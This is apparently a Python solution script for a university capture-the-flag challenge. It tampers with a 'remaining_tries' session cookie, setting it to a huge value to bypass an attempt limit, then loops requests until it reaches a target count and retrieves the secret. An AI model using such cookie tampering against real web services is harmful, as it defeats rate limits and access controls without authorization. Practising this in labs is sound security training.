import requests

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt:23054"

s = requests.Session()
s.get(SERVER)

for cookie in s.cookies:
    if cookie.name == "remaining_tries":
        cookie.value = str(10**9)

target = s.get(SERVER + "/hello").text.split("<br>")[0].split(" ")[-1].removesuffix(".")
ini = 0

while ini != int(target):
    response = s.get(SERVER + "/more").text.split("<br>")[0].split(" ")[-1]
    ini += int(response)

secret = s.get(SERVER + "/finish").text
print(secret)